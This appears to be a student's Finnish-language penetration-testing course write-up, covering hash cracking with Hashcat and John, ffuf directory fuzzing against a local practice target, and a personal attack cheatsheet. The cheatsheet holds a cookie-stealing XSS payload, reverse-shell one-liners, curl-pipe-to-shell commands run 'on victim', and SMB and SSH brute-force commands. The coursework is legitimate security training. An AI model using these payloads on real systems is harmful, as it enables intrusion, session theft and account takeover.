Tehtävänanto on Tero Karvisen [Penetration testing](https://terokarvinen.com/2023/tunkeutumistestaus-2023-kevat/) kurssilta. Lähdin tekemään tehtäviä 8.5 pidettyjen oppituntien pohjalta. Kaikki tehtävät on tehty virtuaalikoneella, Kali Linuxilla.

![2023-04-18_14-54](https://user-images.githubusercontent.com/112076418/232769353-716e981c-d903-4e3f-bdb6-af80887f9b07.png)


### x) Lue ja tiivistä (Tässä x-alakohdassa ei tarvitse tehdä testejä tietokoneella, vain lukeminen tai kuunteleminen ja tiivistelmä riittää. Tiivistämiseen riittää muutama ranskalainen viiva.)

**Karvinen 2022: [Cracking Passwords with Hashcat](https://terokarvinen.com/2022/cracking-passwords-with-hashcat/)**

- 'Hashing' on yksisuuntainen funktio, joka muuttaa salasanan sekalaiseksi merkkijonoksi. 
- Salasanan `summer` hash on esimerkiksi `6b1628b016dff46e6fa35684be6acc96`.
- Hashia ei ole mahdollista muuttaa tekstiksi, mutta tietokone voidaan laittaa vertaamaan hashia sanakirjan sanoihin ja sitä kautta saamaan selville täsmäävätkö ne.

Hashid ja hashcat asennus:
```bash
$ sudo apt-get -y install hashid hashcat
```

Hashin tyypin selvitys, tuloksista usein joku kolmesta ensimmäisestä on oikea tyyppi:
```bash
$ hashid -m 6b1628b016dff46e6fa35684be6acc96
Analyzing '6b1628b016dff46e6fa35684be6acc96'
[+] MD2 
[+] MD5 [Hashcat Mode: 0]
[+] MD4 [Hashcat Mode: 900]
...
```
Hashin murtaminen hashcatilla komennolla:
```bash
$ hashcat -m 0 '6b1628b016dff46e6fa35684be6acc96' rockyou.txt -o solved
```

`-m 0` komento valitsee modeksi 0, tyypin MD5 

`6b1628b016dff46e6fa35684be6acc96` on hash, joka halutaan murtaa 

`rockyou.txt` on salasana lista, joihin tietokone vertaa hashia 

`-o solved` tallettaa tulokset tiedostoon nimeltä "solved" 

---

**Karvinen 2023: [Crack File Password With John](https://terokarvinen.com/2023/crack-file-password-with-john/)**

Debian 11-Bullseye työkalujen ja kirjastojen asennus
```bash
$ sudo apt-get -y install micro bash-completion git build-essential libssl-dev zlib1g zlib1g-dev zlib-gst libbz2-1.0 libbz2-dev atool zip wget
$ git clone --depth=1 https://github.com/openwall/john.git
$ cd john/src/	
$ ./configure
$ make -s clean && make -sj4
$ $HOME/john/run/john
```

Package | Purpose
-- | --
micro | Text editor
bash-completion | Use tab to complete file names
git | Clone (copy) Jumbo John source code
build-essential | C compiler and related tools
libssl-dev | John requirements
zlib1g zlib1g-dev zlib1g-gst | For John ZIP support
libbz2-1.0 libbz2-dev | For John 7zip support
atool zip | Compression tools, 'aunpack foo.zip', 'unzip foo.zip'
wget | Web downloader for command line

<br>

ZIP tiedoston salasanan murtaminen on kaksi vaiheinen prosessi, jossa ensin erotetaan ZIP tiedostosta hash, ja sen jälkeen murretaan se. 
```
$ zip2john tiedosto.zip > hash
$ john hash
```
```bash
$ $HOME/john/run/zip2john tero.zip >tero.zip.hash
$ $HOME/john/run/john tero.zip.hash 
```
John the Ripper Jumbo pystyy murtamaan monia eri formaatteja, kuten:
```
1password 7z DPAPImk adxcsouf aem aix aix andotp androidbackup androidfde ansible apex apop applenotes aruba atmail axcrypt bestcrypt bestcryptve bitcoin bitlocker bitshares bitwarden bks blockchain cardano ccache cisco cracf dashlane deepsound diskcryptor dmg dmg ecryptfs ejabberd electrum encdatavault encfs enpass ethereum filezilla geli gpg hccap hccapx htdigest ibmiscanner ikescan itunes_backup iwork kdcdump keepass keychain keyring keystore kirbi known_hosts krb kwallet lastpass ldif libreoffice lion lion lotus luks mac mac mcafee_epo monero money mongodb mosquitto mozilla multibit neo network office openbsd_softraid openssl padlock pcap pdf pem pfx pgpdisk pgpsda pgpwde prosody ps_token pse putty pwsafe racf radius radius rar restic sap sense signal sipdump ssh sspr staroffice strip telegram test_tezos tezos truecrypt uaf vdi vmx wpapcap zed zip
```

---

**Karvinen 2023: [Find Hidden Web Directories - Fuzz URLs with ffuf](https://terokarvinen.com/2023/fuzz-urls-find-hidden-directories/)**

Fuff on gobusterin ja dirbusterin kaltainen työkalu, jolla voidaan löytää web-sivuilta piilotettuja sivuja, kansioita ja paljon muuta.

Fuff työkalun asennus:
```bash
$ wget https://github.com/ffuf/ffuf/releases/download/v2.0.0/ffuf_2.0.0_linux_amd64.tar.gz
$ tar -xf ffuf_2.0.0_linux_amd64.tar.gz
$ ./ffuf

Fuzz Faster U Fool - v2.0.0
```
Fuff työkalun käyttö:
```bash
$ ./ffuf -w common.txt -u http://127.0.0.2:8000/FUZZ
```
`-w` wordlist, eli sanakirja, joiden sanoja ohjelma kokeilee sanan FUZZ tilalla

`-u` verkko-osoite 

Tuloksia on mahdollista filtteröidä, jos ne eivät ole haluttuja:
```bash
 -fc  Filter HTTP status codes from response. Comma separated list of codes and ranges
 -fl  Filter by amount of lines in response. Comma separated list of line counts and ranges
 -fmode  Filter set operator. Either of: and, or (default: or)
 -fr  Filter regexp
 -fs  Filter HTTP response size. Comma separated list of sizes and ranges
 -ft  Filter by number of milliseconds to the first response byte, either greater or less than. EG: >100 or <10
 -fw  Filter by amount of words in response. Comma separated list of word counts and ranges
```

---

### y) The SUPER ultimate Hakk3r Che33tsheet 0.0.1. Tee tiivistelmä omista ja kavereiden parhaista tunketumistekniikoista. Ole täsmällinen, liitä komennot mukaan. Tämän kohdan vastaus lienee pidempi kuin aiempien x-tehtävien. Viittaa lähteisiin. Tässä alakohdassa ei tarvitse ajaa komentoja tietokoneella.

Portscanning

NMAP
```bash
$ sudo nmap -sC -sV {target_IP} -p-
// -sC | default script scan
// -sV | determine service/version info
// -p- | scan ports from 1 - 65535
// -oA {filename} | save output to a file
```
More: https://www.stationx.net/nmap-cheat-sheet/

---

Scan website for pages & hidden directiories

GOBUSTER
```bash
$ gobuster dir -u http://{target_IP}/ -w /usr/share/wordlists/dirb/common.txt

$ gobuster dns -d example.com -w /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-5000.txt 
$ gobuster vhost -u http://{target_IP} -w /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-5000.txt 


// dir | directories
// vhost & dns | subdomains
// -u | url
// -w | wordlist
```
https://www.kali.org/tools/gobuster/

<br>

FFUF
```bash
$ ffuf -u http://{IP}/FUZZ -w /usr/share/wordlists/dirb/common.txt 

$ ffuf -u http://{IP}/ -H "Host: FUZZ.example.com" -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -fs 154

// -u | url
// -w | wordlist
// -e .aspx,.html,.php,.txt | file extensions
```
https://www.kali.org/tools/ffuf/

```bash
whatweb localhost:8080   //scan webserver for information
```

---

SMBCLIENT

```bash
$ smbclient -L {target_IP} 
// -L, --list=HOST                              Get a list of shares available on a host

$ smbclient \\\\{target_IP}\\{sharename}
// Connect to share

$ nxc smb {target_IP} -u 'a' -p '' --shares
// check available shares & permissions with netexec
$ nxc smb {target_IP} -u guest -p '' --rid-brute
// rid-brute to find usernames
$ nxc smb {target_IP} -u usernames.txt -p 'password' --continue-on-success
// bruteforce to find username matching with the password
```
smbclient commands: https://www.computerhope.com/unix/smbclien.htm

---

Login cracker

HYDRA
```bash
$ hydra -L {USER_FILE} -P /usr/share/wordlists/metasploit/unix_passwords.txt ssh://{target_IP}
// -L | usernames file
// -P | passwords file
// -l | username
// -p | password
// -s | define port other than default port
// -e nsr | try "n" null password, "s" login as pass and/or "r" reversed login
```
https://www.kali.org/tools/hydra/

---

Hash and password cracking 

HASHID, HASHCAT
```bash
$ hashid -m 'f8ddb9cbb321d7dfbf6cb059736f0b3d' // analyze hashcat mode
[+] MD5 [Hashcat Mode: 0]

$ hashcat -m 0 'f8ddb9cbb321d7dfbf6cb059736f0b3d' /usr/share/wordlists/rockyou.txt
// hashcat -m | set hashcat mode
// /usr/share/wordlists/rockyou.txt | provide a wordlist
```
https://www.kali.org/tools/hashid/
https://www.kali.org/tools/hashcat/
 
<br>

JOHN

```bash
$ {file format}2john secret_file.{file format} > new_file
$ john new_file

example.

$ zip2john folder.zip > new_folder
$ john new_folder

// --wordlist={path to file}
```

https://www.kali.org/tools/john/

---
STEAL COOKIES

```
$ python3 -m http.server 8000

Burp HTTP Request:
<script>var i=new Image(); i.src="http://{IP}:8000/?cookie="+btoa(document.cookie);</script>
```

---

Base64 encode & decode

```bash
$ echo "secret nakkipaketti" | base64                                                                                                                     
c2VjcmV0IG5ha2tpcGFrZXR0aQo=

$ echo "c2VjcmV0IG5ha2tpcGFrZXR0aQo=" | base64 -d                                                                                                         
secret nakkipaketti
```

Hexadecimal encode & decode

```bash
$ echo -n 'murtovaras' | xxd -p
6d7572746f7661726173

$ echo -n '6d7572746f7661726173' | xxd -r -p
murtovaras
```
---

MySQL commands
```bash
$ mysql -h {target_IP} -u {user}
$ psql -h 0.0.0.0 -p {port} -U {user} //postgres

SHOW databases; | Prints out the databases we can access.
USE {database_name}; | Set to use the database named {database_name}.
SHOW tables; | Prints out the available tables inside the current
database.
SELECT * FROM {table_name}; | Prints out all the data from the table {table_name}.
```
MySQL commands:
https://medium.com/@mandeepkaur1/a-list-of-mysql-commands-c4d0d244aa5c

PSQL commands:
https://www.commandprompt.com/education/postgresql-basic-psql-commands/

---

Extract data from files

BINWALK

```bash
$ binwalk file | Displays the embedded data in the given file
$ binwalk -e file | Displays and extracts the data from the given file
$ binwalk --dd ".*" file | Displays and extracts the data from the given file
```

<br>

EXIFTOOL

```bash
$ exiftool file | shows the metadata of the given file
```

<br>

STEGOSUITE

```bash
$ stegosuite extract -k {password} {file}  | extract data from given file
```
---

Few really good tips I got from a fellow student [Sicki](https://github.com/therealhalonen/penetration_testing/blob/master/h5/personal_cheatsheet.md)

**When inside a system:**

Improved shell:
```
$ python3 -c 'import pty; pty.spawn("/bin/bash")'

CTRL + z

$ stty raw -echo; fg
$ export TERM=xterm

if there is no shell, you can try:
$ script /dev/null -c bash
```
```
$ rm /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/bash -i 2>&1 | nc <IP> <PORT> >/tmp/f
```

Find files or ways to escalate privileges
```bash
$ sudo -l
$ -perm -4000 // find SUID
$ -perm -2000 // find GUID
$ netstat -tulnp // listening ports
$ ss -ltnp // listening Ports
$ find / -perm -o+r // find readable
$ find / -name {filename} 2>/dev/null // send error messages to a blackhole
$ find / -user {username} -group {groupname} -size {} 2>/dev/null // find files by username, groupname and/or size
```

Download hosted files to victim computer:

```bash
$ python -m http.server 8000 # On host
$ wget {host_IP}:8000/{filename} # On victim

or 

nc -nlvp {port} > /path/to/file.sh # On victim
nc {target_IP} {port} < file.sh # On host
```
OR 

Run script over the network:

```bash
# Local network
$ python3 -m http.server 8000 # On host
$ curl {ip_address}/script.sh | sh # On victim

# Without curl
$ nc -q 5 -lvnp 8000 < script.sh # On host
$ cat < /dev/tcp/{ip_address}/{port} | sh # On victim
```

Setting up netcat listener for a reverse shell

```
$ nc -nlvp {port} # On host
```
Reverse shell execute examples:
``` 
Host a file reverse shell file shell.sh:
$ echo "/bin/bash -c 'exec bash -i >& /dev/tcp/10.10.16.27/4444 0>&1'" > shell.sh
$ python -m http.server 8000
$ nc -nlvp 4444
$ curl {ip_address}/shell.sh | bash # On victim

-

bash -i >& /dev/tcp/{host_IP}/{port} 0>&1

php -r '$sock=fsockopen("{host_IP}",{port});exec("/bin/sh -i <&3 >&3 2>&3");

nc -e /bin/sh {host_IP} {port}

python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("{host_IP}",{port}));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'

```
---
Cool random stuff
```
#!/bin/bash

# Define variables
password='passwordhere'
domain_or_ip="ipaddresshere"
share="sharename"   # replace with the SMB share you want to access

# Loop through the file with usernames
while IFS= read -r username; do
    echo "Trying username: $username with password: $password"
    
    # Attempt to connect using smbclient
    smbclient //$domain_or_ip/$share -U $username%$password -c exit

    # Check the exit status to determine if the login was successful
    if [ $? -eq 0 ]; then
        echo "Login successful for user: $username"
    else
        echo "Login failed for user: $username"
    fi
done < userz.txt
```

```
$ ldapdomaindump ldap://<ip> -u 'domain\username' -p 'password' 
```

---

Good sources:

Curated list of Unix binaries that can be used to bypass local security restrictions in misconfigured systems \
https://gtfobins.github.io/

Reverse shell cheatsheet \
https://pentestmonkey.net/cheat-sheet/shells/reverse-shell-cheat-sheet

Metasploitable 2 Exploitability Guide \
https://docs.rapid7.com/metasploit/metasploitable-2-exploitability-guide/










### a) Asenna Hashcat ja testaa sen toiminta murtamalla esimerkkisalasana.

Hashcat ja Hashid työkalut tulevat Kali Linuxin mukana valmiiksi asennettuina. Työkalut saa tarvittaessa asennettua komennolla:
```bash
$ sudo apt-get -y install hashid hashcat
```
Testasin hashcatin toimintaa murtamalla Teron [artikkelin](https://terokarvinen.com/2022/cracking-passwords-with-hashcat/) mukaisen esimerkkihashin `'6b1628b016dff46e6fa35684be6acc96'`

Ensin piti selvittää hashin tyyppi hashid työkalun avulla.

`hashid -m` komennolla sain selville todennäköisen hash tyypin ja mode numeron:

```bash
┌──(kali㉿kali)-[~/hashcat]
└─$ hashid -m 6b1628b016dff46e6fa35684be6acc96
Analyzing '6b1628b016dff46e6fa35684be6acc96'
[+] MD2 
[+] MD5 [Hashcat Mode: 0]
[+] MD4 [Hashcat Mode: 900]
[+] Double MD5 [Hashcat Mode: 2600]
[+] LM [Hashcat Mode: 3000]
...
```

MD5 on yleinen hash tyyppi ja se löytyi hashid:n antamien tyyppien kärkipaikoilta, joten valitsin hashcat modeksi 0. 

`hashcat -m 0 '6b1628b016dff46e6fa35684be6acc96'` komennon perään täytyi vielä syöttää sanalista, joihin hashia verrataan. Käytin Kali Linuxissa valmiiksi olevaa isoa sanalistaa `rockyou.txt` tiedostoa, joka sijaitsee polussa /usr/share/wordlists/rockyou.txt

Sanalistan saa ladattua myös [githubista](https://github.com/danielmiessler/SecLists/raw/master/Passwords/Leaked-Databases/rockyou.txt.tar.gz)
```
$ wget https://github.com/danielmiessler/SecLists/raw/master/Passwords/Leaked-Databases/rockyou.txt.tar.gz
$ tar xf rockyou.txt.tar.gz
$ rm rockyou.txt.tar.gz
```
Sitten syötin komennon kokonaisuudessaan: `hashcat -m 0 '6b1628b016dff46e6fa35684be6acc96' /usr/share/wordlists/rockyou.txt`
```bash
┌──(kali㉿kali)-[~/hashcat]
└─$ hashcat -m 0 '6b1628b016dff46e6fa35684be6acc96' /usr/share/wordlists/rockyou.txt                                                                         
hashcat (v6.2.6) starting

Dictionary cache hit:
* Filename..: /usr/share/wordlists/rockyou.txt
* Passwords.: 14344385
* Bytes.....: 139921507
* Keyspace..: 14344385

6b1628b016dff46e6fa35684be6acc96:summer 
```
Sain hashin murrettua ja hashin takaa löytyi sana 'summer'. 

--show komennolla voin tarkastella myös tulosta.

```bash
┌──(kali㉿kali)-[~/hashcat]
└─$ hashcat -m 0 '6b1628b016dff46e6fa35684be6acc96' /usr/share/wordlists/rockyou.txt --show                                                                  
6b1628b016dff46e6fa35684be6acc96:summer
```

Jos haluaisin tallentaa tulokset erilliseen tiedostoon, niin lisäisin komennon perään `-o tulokset`


```bash
┌──(kali㉿kali)-[~/hashcat]
└─$ hashcat -m 0 '6b1628b016dff46e6fa35684be6acc96' /usr/share/wordlists/rockyou.txt -o tulokset

┌──(kali㉿kali)-[~/hashcat]
└─$ cat tulokset                                                                                                                  
6b1628b016dff46e6fa35684be6acc96:summer
```
Kokeilin harjoitusmielessä luoda itse oman hashin ja murtaa sen:
```bash
┌──(kali㉿kali)-[~/hashcat]
└─$ echo -n "winter" | md5sum
f6432274349b5cb93433f8ed886a3f37  -

┌──(kali㉿kali)-[~/hashcat]
└─$ hashcat -m 0 'f6432274349b5cb93433f8ed886a3f37' /usr/share/wordlists/rockyou.txt -o tulokset                                  
hashcat (v6.2.6) starting
...
Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 0 (MD5)
Hash.Target......: f6432274349b5cb93433f8ed886a3f37
Time.Started.....: Thu May 11 05:29:37 2023 (0 secs)
Time.Estimated...: Thu May 11 05:29:37 2023 (0 secs)
Kernel.Feature...: Pure Kernel
Guess.Base.......: File (/usr/share/wordlists/rockyou.txt)
Guess.Queue......: 1/1 (100.00%)
Speed.#1.........:  1062.7 kH/s (0.11ms) @ Accel:256 Loops:1 Thr:1 Vec:8
Recovered........: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)
Progress.........: 1024/14344385 (0.01%)
Rejected.........: 0/1024 (0.00%)
Restore.Point....: 512/14344385 (0.00%)
Restore.Sub.#1...: Salt:0 Amplifier:0-1 Iteration:0-1
Candidate.Engine.: Device Generator
Candidates.#1....: hockey -> bethany
Hardware.Mon.#1..: Util: 50%

Started: Thu May 11 05:29:36 2023
Stopped: Thu May 11 05:29:39 2023

┌──(kali㉿kali)-[~/hashcat]
└─$ cat tulokset                                                                                                                  
6b1628b016dff46e6fa35684be6acc96:summer
f6432274349b5cb93433f8ed886a3f37:winter

```


### b) Salainen, mutta ei multa. Ratkaise dirfuzt-1 artikkelista Karvinen 2023: [Find Hidden Web Directories - Fuzz URLs with ffuf](https://terokarvinen.com/2023/fuzz-urls-find-hidden-directories/)

![2023-05-11_12-41](https://github.com/miljonka/Tunkeutumistestaus/assets/112076418/1e8fb696-58eb-4e52-adf2-19051f55db02)


Aloitin lataamalla tiedoston dirfuzt-1, joka toimii harjoitusmaalina piilotettujen tiedostojen löytämiseen:
```bash
┌──(kali㉿kali)-[~]
└─$ wget https://terokarvinen.com/2023/fuzz-urls-find-hidden-directories/dirfuzt-1  

┌──(kali㉿kali)-[~]
└─$ ls -la dirfuzt-1                                                                                                              
-rw-r--r-- 1 kali kali 2603332 May 10 13:06 dirfuzt-1

```
Tiedostosta piti tehdä ajettava, jotta se voitiin käynnistää. Tein tiedostosta ajettavan käyttäjälle kali.
```bash
┌──(kali㉿kali)-[~]
└─$ chmod u+x dirfuzt-1                                                                                                           

┌──(kali㉿kali)-[~]
└─$ ls -la dirfuzt-1                                                                                                           
-rwxr--r-- 1 kali kali 2603332 May 10 13:06 dirfuzt-1
```

Sitten käynnistin tiedoston ja avasin osoitteen mukaisen web-sivun
```bash
┌──(kali㉿kali)-[~]
└─$ ./dirfuzt-1                                                                                                                   
Learn more at TeroKarvinen.com
http://127.0.0.2:8000
```

![2023-05-11_12-40](https://github.com/miljonka/Tunkeutumistestaus/assets/112076418/0d1f40f5-863d-4c7b-93e1-efc308a82395)

Fuff työkalu tulee Kali Linuxissa valmiiksi asennettuna, mutta sen voi ladata ja asentaa myös komennolla:

```
$ sudo apt install ffuf
```

Aloitin lukemalla ffuf työkalun --help sivut, jotta näkisin tarvittavan komennon rakenteen ja muut tarpeelliset parametrit

```bash
┌──(kali㉿kali)-[~]
└─$ ffuf --help                                                                                                                                             
Fuzz Faster U Fool - v2.0.0-dev

EXAMPLE USAGE:
  Fuzz file paths from wordlist.txt, match all responses but filter out those with content-size 42.
  Colored, verbose output.
    ffuf -w wordlist.txt -u https://example.org/FUZZ -mc all -fs 42 -c -v

  Fuzz Host-header, match HTTP 200 responses.
    ffuf -w hosts.txt -u https://example.org/ -H "Host: FUZZ" -mc 200

  Fuzz POST JSON data. Match all responses not containing text "error".
    ffuf -w entries.txt -u https://example.org/ -X POST -H "Content-Type: application/json" \
      -d '{"name": "FUZZ", "anotherkey": "anothervalue"}' -fr "error"

  Fuzz multiple locations. Match only responses reflecting the value of "VAL" keyword. Colored.
    ffuf -w params.txt:PARAM -w values.txt:VAL -u https://example.org/?PARAM=VAL -mr "VAL" -c

```
Fuff työkalun käyttö yksinkertaisuudessaan:
```
ffuf -w wordlist.txt -u https://example.org/FUZZ
```

Lähdin etsimään piilotettuja osoitteita syöttämällä oikeat tiedot esimerkkien tilalle. Sanalistana käytin tässä Kali Linuxin valmista sanalistaa `common.txt`, joka sijaitsi polussa `/usr/share/wordlists/seclists/Discovery/Web-Content/common.txt`.

Tarvittaessa sanalistan voi myös ladata osoitteesta komennolla:
```
$ wget https://raw.githubusercontent.com/danielmiessler/SecLists/master/Discovery/Web-Content/common.txt
```
Suorittaminen ja tulokset:
```bash
┌──(kali㉿kali)-[~]
└─$ ffuf -w /usr/share/wordlists/seclists/Discovery/Web-Content/common.txt -u http://127.0.0.2:8000/FUZZ

        /'___\  /'___\           /'___\       
       /\ \__/ /\ \__/  __  __  /\ \__/       
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\      
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/      
         \ \_\   \ \_\  \ \____/  \ \_\       
          \/_/    \/_/   \/___/    \/_/       

       v2.0.0-dev
________________________________________________

 :: Method           : GET
 :: URL              : http://127.0.0.2:8000/FUZZ
 :: Wordlist         : FUZZ: /usr/share/wordlists/seclists/Discovery/Web-Content/common.txt
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200,204,301,302,307,401,403,405,500
________________________________________________

[Status: 200, Size: 154, Words: 9, Lines: 10, Duration: 0ms]
    * FUZZ: .listings

[Status: 200, Size: 154, Words: 9, Lines: 10, Duration: 0ms]
    * FUZZ: .listing

[Status: 200, Size: 154, Words: 9, Lines: 10, Duration: 0ms]
    * FUZZ: .htpasswd

[Status: 200, Size: 154, Words: 9, Lines: 10, Duration: 0ms]
    * FUZZ: .htaccess

...
...
```
Sain paljon tuloksia. Ensimmäiset neljä eivät vieneet minnekkään, vaikka vastauksena sain [Status: 200 OK], joten päätin suodattaa tulokset koon mukaan `-fs` komennolla. Suodatin pois kaikki vastaukset, jotka olivat kooltaan 154 antamalla aikaisemman komennon ja lisäämällä loppuun filtterin `-fs 154`.

```bash
┌──(kali㉿kali)-[~]
└─$ ffuf -w /usr/share/wordlists/seclists/Discovery/Web-Content/common.txt -u http://127.0.0.2:8000/FUZZ -fs 154                                            

        /'___\  /'___\           /'___\       
       /\ \__/ /\ \__/  __  __  /\ \__/       
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\      
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/      
         \ \_\   \ \_\  \ \____/  \ \_\       
          \/_/    \/_/   \/___/    \/_/       

       v2.0.0-dev
________________________________________________

 :: Method           : GET
 :: URL              : http://127.0.0.2:8000/FUZZ
 :: Wordlist         : FUZZ: /usr/share/wordlists/seclists/Discovery/Web-Content/common.txt
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200,204,301,302,307,401,403,405,500
 :: Filter           : Response size: 154
________________________________________________

[Status: 200, Size: 178, Words: 6, Lines: 11, Duration: 9ms]
    * FUZZ: .git/logs/

[Status: 200, Size: 178, Words: 6, Lines: 11, Duration: 9ms]
    * FUZZ: .git/index

[Status: 200, Size: 178, Words: 6, Lines: 11, Duration: 9ms]
    * FUZZ: .git/config

[Status: 200, Size: 178, Words: 6, Lines: 11, Duration: 9ms]
    * FUZZ: .git/HEAD

[Status: 301, Size: 41, Words: 3, Lines: 3, Duration: 9ms]
    * FUZZ: .git

[Status: 301, Size: 64, Words: 3, Lines: 3, Duration: 0ms]
    * FUZZ: render/https://www.google.com

[Status: 200, Size: 182, Words: 6, Lines: 11, Duration: 5ms]
    * FUZZ: wp-admin

:: Progress: [4713/4713] :: Job [1/1] :: 0 req/sec :: Duration: [0:00:00] :: Errors: 0 ::
```
Nyt näytti paremmalta ! Tehtävänannossa pyydettiin löytämään Admin sivu ja versionhallintaan liittyvä sivu. Lähdin kokeilemaan `wp-admin` ja `.git` sivuja.

![2023-05-11_13-12](https://github.com/miljonka/Tunkeutumistestaus/assets/112076418/b4159e56-a729-4604-8123-918fe69ad165)

![2023-05-11_13-13](https://github.com/miljonka/Tunkeutumistestaus/assets/112076418/7cf8327b-dcb4-4b34-9a52-578c2d5c5616)

Sain talteen kaksi lippua sivuilta, joissa näytti olevan tiivisteet murrettaviksi
```
FLAG{tero-wpadmin-3364c855a2ac87341fc7bcbda955b580}
FLAG{tero-git-3cc87212bcd411686a3b9e547d47fc51}
```
Tallensin oletetut tiivisteet tiedostoon nimeltä hashes
```bash
┌──(kali㉿kali)-[~]
└─$ cat hashes
3364c855a2ac87341fc7bcbda955b580
3cc87212bcd411686a3b9e547d47fc51
```

Kokeilin murtaa tiivisteet oletuksena, että ne ovat MD5 tyyppiä.
```
┌──(kali㉿kali)-[~]
└─$ hashcat -m 0 hashes /usr/share/wordlists/rockyou.txt 
hashcat (v6.2.6) starting
...
Dictionary cache hit:
* Filename..: /usr/share/wordlists/rockyou.txt
* Passwords.: 14344385
* Bytes.....: 139921507
* Keyspace..: 14344385

3cc87212bcd411686a3b9e547d47fc51:raindrop                 
3364c855a2ac87341fc7bcbda955b580:peruna   
...
```
git sivun murrettu hash oli `raindrop` ja wp-admin sivun murretu hash oli `peruna`

### c) Asenna John the Ripper ja testaa sen toiminta murtamalla jonkin esimerkkitiedoston salasana. & 
### l) Vapaaehtoinen: Murra jonkin itse tekemäsi tiedoston salasana. Onnistuuko muillakin kuin zip:llä?

John the Ripper on valmiiksiasennettu Kali Linuxissa, mutta sen voi ladata ja asentaa komennolla:

```bash
sudo apt-get install john
```
tai vaihtoehtoisesti [Karvisen](https://terokarvinen.com/2023/crack-file-password-with-john/) artikkelin mukaisella ohjeella.

Aloitin tekemällä itselleni tiedoston joka sisältää "salasanoja"
```bash
┌──(kali㉿kali)-[~/john]
└─$ echo "salasanoja" > file.txt
```
Sitten paketoin `file.txt` tiedoston ZIP tiedostoksi nimeltä `paketti.zip` ja annoin sille salasanan  



```bash
┌──(kali㉿kali)-[~/john]
└─$ zip -e paketti.zip file.txt     // -e = encrypt  
Enter password: 
Verify password: 
  adding: file.txt (stored 0%)

┌──(kali㉿kali)-[~/john]
└─$ ls
file.txt  paketti.zip 
```
Kun pakettia yritti purkaa unzip komennolla, niin siitä huomasi, että se vaati salasanan
```
┌──(kali㉿kali)-[~/john]
└─$ unzip paketti.zip                                                                                                                                       
Archive:  paketti.zip
[paketti.zip] file.txt password: 
```

Ei muutakuin johnille soitto.

Ensin täytyi muuttaa paketti.zip oikeaan muotoon, tässä tapauksessa pakettihash nimiseen tiedostoon:
```
┌──(kali㉿kali)-[~/john]
└─$ zip2john paketti.zip > pakettihash                                                                                                                      
ver 1.0 efh 5455 efh 7875 paketti.zip/file.txt PKZIP Encr: 2b chk, TS_chk, cmplen=23, decmplen=11, crc=1668FDFB ts=3E67 cs=3e67 type=0
```

Sitten aloin murtamaan pakettihash tiedostoa

```bash
┌──(kali㉿kali)-[~/john]
└─$ john pakettihash 
Using default input encoding: UTF-8
Loaded 1 password hash (PKZIP [32/64])
Will run 2 OpenMP threads
Proceeding with single, rules:Single
Press 'q' or Ctrl-C to abort, almost any other key for status
Almost done: Processing the remaining buffered candidate passwords, if any.
Proceeding with wordlist:/usr/share/john/password.lst

admin            (paketti.zip/file.txt)     

1g 0:00:00:00 DONE 2/3 (2023-05-11 07:57) 20.00g/s 859560p/s 859560c/s 859560C/s 123456..Peter
Use the "--show" option to display all of the cracked passwords reliably
Session completed. 
```
Salasanaksi paljastui `admin`. Kokeilin purkaa tiedoston `paketti.zip` salasanalla `admin` onnistuneesti:

```bash
┌──(kali㉿kali)-[~/john]
└─$ unzip paketti.zip                                                                                                                                       
Archive:  paketti.zip
[paketti.zip] file.txt password: 
replace file.txt? [y]es, [n]o, [A]ll, [N]one, [r]ename: r
new name: file2.txt
 extracting: file2.txt               

┌──(kali㉿kali)-[~/john]
└─$ cat file2.txt                                                                                                                                           
salasanoja
```

***


**_GPG Tiedoston salaaminen ja murtaminen_**

Aloitin tekemällä tekstitiedoston, jonka sisällöksi tuli "salaista tietoa":

```bash
┌──(kali㉿kali)-[~/john]
└─$ echo "salaista tietoa" > tiedosto.txt

┌──(kali㉿kali)-[~/john]
└─$ cat tiedosto.txt 
salaista tietoa
```
Tämän jälkeen salasin tiedoston käyttäen [GPG](https://gnupg.org/) työkalua. Käytin komentoa `gpg -c tiedosto.txt`
```
-c, --symmetric                    encryption only with symmetric cipher
```

```bash
┌──(kali㉿kali)-[~/john]
└─$ gpg -c tiedosto.txt                                                                                                                                     
```
Tiedostolle piti syöttää salasana:

![2023-05-11_14-04](https://github.com/miljonka/Tunkeutumistestaus/assets/112076418/1bf8c8eb-bb04-43dc-b8d1-916c777f94fe)

```bash
┌──(kali㉿kali)-[~/john]
└─$ cat tiedosto.txt.gpg 
�       �YS�!�u���P2���(S��mMth��q��pc����G�$���▒P���.��^7G,��I���q1���ǾW@�*���TTj��w;#y�
```
Nyt minulla oli salattu tiedosto. Poistin alkuperäisen tiedoston komennolla `rm tiedosto.txt`

```bash
┌──(kali㉿kali)-[~/john]
└─$ rm tiedosto.txt                                                                                                                                         

┌──(kali㉿kali)-[~/john]
└─$ ls                                                                                                                                                      
tiedosto.txt.gpg
```



Muutin tiedoston gpg hash muotoon, jotta john voi ratkaista sen 
```bash
┌──(kali㉿kali)-[~/john]
└─$ gpg2john tiedosto.txt.gpg > hash

File tiedosto.txt.gpg

┌──(kali㉿kali)-[~/john]
└─$ cat hash                                                                                                                                                
$gpg$*0*79*32ff92fe04280e53b0cd6d4d137468ddcc9d16e57198b47063b4b4d7d147e62495f68518508719beb92ee9935e37472cad8b49bc93a07131a681cac7be5740972abee0f554546af0f8773b2379df15*3*18*2*9*65011712*ff59539f219a75f9
```

Sitten laitoin johnin murtamaan hash tiedostoa
```bash
┌──(kali㉿kali)-[~/john]
└─$ john hash
Using default input encoding: UTF-8
Loaded 1 password hash (gpg, OpenPGP / GnuPG Secret Key [32/64])
